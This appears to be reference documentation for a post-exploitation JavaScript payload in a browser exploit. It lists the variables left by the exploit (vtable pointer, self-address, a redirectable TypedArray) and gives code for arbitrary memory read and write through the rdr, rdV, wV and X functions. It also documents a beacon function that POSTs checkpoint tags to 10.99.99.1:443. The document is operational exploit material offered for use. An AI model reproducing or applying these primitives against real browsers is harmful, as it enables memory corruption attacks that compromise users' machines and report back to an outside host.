# Payload Primitives

Functions available inside the `setTimeout(function(){ ... }, 100)` payload block after the exploit lands.

## Available at payload point

| Name | Signature | Description |
|------|-----------|-------------|
| `vt` | Number | Vtable pointer (per-boot, from exploit) |
| `sa` | Number | Self-address of h0 backing store |
| `d2` | Number | Offset within h0 for adjacent TypedArray cell |
| `varr` | Uint8Array | The redirectable TypedArray (backing store at sa+offset) |
| `h0` | Uint8Array | The SAB data buffer at address `sa`, size 192 |
| `face1` | — | FontFace reference for CSS oracle |
| `bs(msg)` | void | Beacon sender: `POST /beacon/T14V-{msg}` to 10.99.99.1:443 |
| `hex(n)` | String | Number → `0x` hex string |
| `rd6(off)` | Number | Read 6 bytes from h0 at offset, as Number (LE) |
| `wr6(off,v)` | void | Write 6 bytes of v to h0 at offset (LE) |
| `rd4u(off)` | Number | Read 4 bytes unsigned from h0 at offset |

## Core R/W primitives

### `rdr(addr, len)` — Redirect varr backing store

Redirects `varr`'s backing store pointer to read/write `len` bytes starting at `addr`. After calling rdr, `varr[0..len-1]` maps to `addr[0..len-1]`. **Must call X() after each use to restore.**

### `rdV(offset)` — Read 6 bytes as Number

Reads bytes `varr[offset..offset+5]` as a little-endian Number (48-bit). **Top 2 bytes (bits 48-63) are LOST** due to Number precision.

### `wV(offset, value)` — Write 6 bytes (**must define in payload**)

```javascript
var wV = function(o,v) {
  for(var i=0;i<6;i++){varr[o+i]=v%256;v=Math.floor(v/256);}
  varr[o+6]=0;varr[o+7]=0;
};
```

Writes 6 bytes of `v` at `varr[o..o+5]` in little-endian, zeros bytes 6-7. **Define with `var`, not `function`.**

### `X()` — Restore varr backing store

Restores `omv`/`oml` back to `h0` at `d2+0x10..0x1B`. **Must call after every rdr+read/write cycle.**

## Standard read/write pattern

```javascript
// READ from addr:
rdr(addr, 8);
var value = rdV(0);  // 48-bit value at addr
X();

// WRITE to addr:
rdr(addr, 8);
wV(0, newValue);     // writes 6 bytes
X();

// VERIFY write:
rdr(addr, 8);
var check = rdV(0);
X();
bs('OK=' + (check === newValue ? 'Y' : 'N'));
```

## Beacon protocol

`bs('TAG')` sends `POST /beacon/T14V-TAG` to the HTTPS server. Use short tags. Each beacon is a network round-trip (~15ms). Keep beacons to essential checkpoints.
